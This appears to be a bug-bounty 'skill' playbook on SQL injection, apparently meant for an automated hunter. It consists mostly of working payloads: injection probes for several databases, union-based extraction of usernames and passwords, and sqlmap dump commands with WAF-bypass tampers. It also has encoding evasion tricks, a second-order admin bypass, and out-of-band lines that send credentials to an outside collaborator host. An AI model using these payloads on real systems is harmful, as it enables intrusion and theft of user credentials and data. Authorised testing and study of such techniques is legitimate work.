# Skill: SQL Injection

## What Pays
Only report SQLi if you can demonstrate one of:
1. **Data exfiltration** — actual rows from the database
2. **Authentication bypass** — login as admin without credentials  
3. **Blind SQLi with confirmed exfiltration** via time/boolean/OOB

Error message alone = informational. Show the data.

## Detection

### Basic Payloads (try on EVERY parameter)
```sql
'           -- single quote error
''          -- double quote (error clears)
`           -- backtick
")          -- close paren
' OR '1'='1
' OR 1=1--
' OR 1=1#
1' ORDER BY 1--
1' ORDER BY 2--
1' ORDER BY 100-- (error on column count exceeded = injectable)
```

### Error-Based Detection
```sql
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--   # MySQL
' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects))-- # MSSQL
' AND 1=(SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- # MySQL
```

### Boolean-Based Blind
```sql
' AND 1=1-- (true: same response)
' AND 1=2-- (false: different response)
' AND SUBSTRING(username,1,1)='a'-- (extract char by char)
```

### Time-Based Blind
```sql
# MySQL
' AND SLEEP(5)--
' AND IF(1=1,SLEEP(5),0)--

# PostgreSQL  
'; SELECT pg_sleep(5)--
' AND 1=1 AND (SELECT 1 FROM pg_sleep(5))--

# MSSQL
'; WAITFOR DELAY '0:0:5'--
' AND 1=1; WAITFOR DELAY '0:0:5'--

# Oracle
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--
```

### Out-of-Band (OOB) — Best for Blind
```sql
# MySQL (Linux with outbound DNS)
' AND LOAD_FILE(CONCAT('\\\\',version(),'.COLLABORATOR.oast.fun\\a'))--

# MSSQL
'; exec master..xp_dirtree '\\COLLABORATOR.oast.fun\a'--

# Oracle
' AND (SELECT UTL_HTTP.REQUEST('http://COLLABORATOR.oast.fun/?d='||version FROM DUAL))--
' UNION SELECT UTL_HTTP.REQUEST('http://COLLABORATOR.oast.fun/?'||username||':'||password) FROM users--
```

## Exploitation — Full Data Extraction

### MySQL Union-Based
```sql
# Step 1: Find column count
' ORDER BY 1-- (increment until error)

# Step 2: Find visible columns
' UNION SELECT NULL,NULL,NULL--
' UNION SELECT 'a',NULL,NULL--  (find string columns)

# Step 3: Extract DB info
' UNION SELECT version(),user(),database()--

# Step 4: List tables
' UNION SELECT table_name,NULL,NULL FROM information_schema.tables WHERE table_schema=database()--

# Step 5: List columns
' UNION SELECT column_name,NULL,NULL FROM information_schema.columns WHERE table_name='users'--

# Step 6: Extract data
' UNION SELECT username,password,email FROM users--
```

### SQLMap (automate everything)
```bash
# Basic
sqlmap -u "https://target.com/product?id=1" --dbs

# POST request
sqlmap -u "https://target.com/login" \
  --data="username=admin&password=test" \
  --dbs

# From Burp request file
sqlmap -r request.txt --dbs --batch

# Extract specific table
sqlmap -r request.txt -D database_name -T users --dump

# Cookie-based
sqlmap -u "https://target.com/api/user" \
  -H "Cookie: session=YOURSESSION" \
  --dbs --level=5 --risk=3

# Tamper scripts for WAF bypass
sqlmap -r request.txt --tamper=space2comment,charencode --dbs

# OOB for blind
sqlmap -r request.txt --technique=Q --dns-domain=COLLABORATOR.oast.fun
```

## WAF Bypass Techniques
```sql
-- Comments as spaces
SELECT/**/username/**/FROM/**/users

-- Case mixing
SeLeCt UsErNaMe FrOm UsErS

-- URL encoding
%53%45%4C%45%43%54 (SELECT)

-- Double URL encoding
%2553%2545%254C%2545%2543%2554

-- Tab/newline instead of space
SELECT%09username%0AFROM%0Dusers

-- Scientific notation
1e0 UNION 1e0 SELECT...

-- MySQL inline comment
/*!UNION*/ /*!SELECT*/ username FROM users

-- SQLMap tampers to try:
# space2comment, charencode, charunicodeencode, between,
# greatest, ifnull2ifisnull, modsecurityversioned, randomcase
```

## Second-Order SQLi
```bash
# Input stored safely, then used unsafely later
# Register: username = admin'--
# Later, the app does: SELECT * FROM users WHERE username='admin'--'
# → SQL query becomes: SELECT * FROM users WHERE username='admin'
# → Logged in as admin!
```

## Tools
```bash
sqlmap     # Swiss army knife
ghauri     # Modern alternative to sqlmap, better WAF bypass
NoSQLMap   # For MongoDB/CouchDB/Redis
```
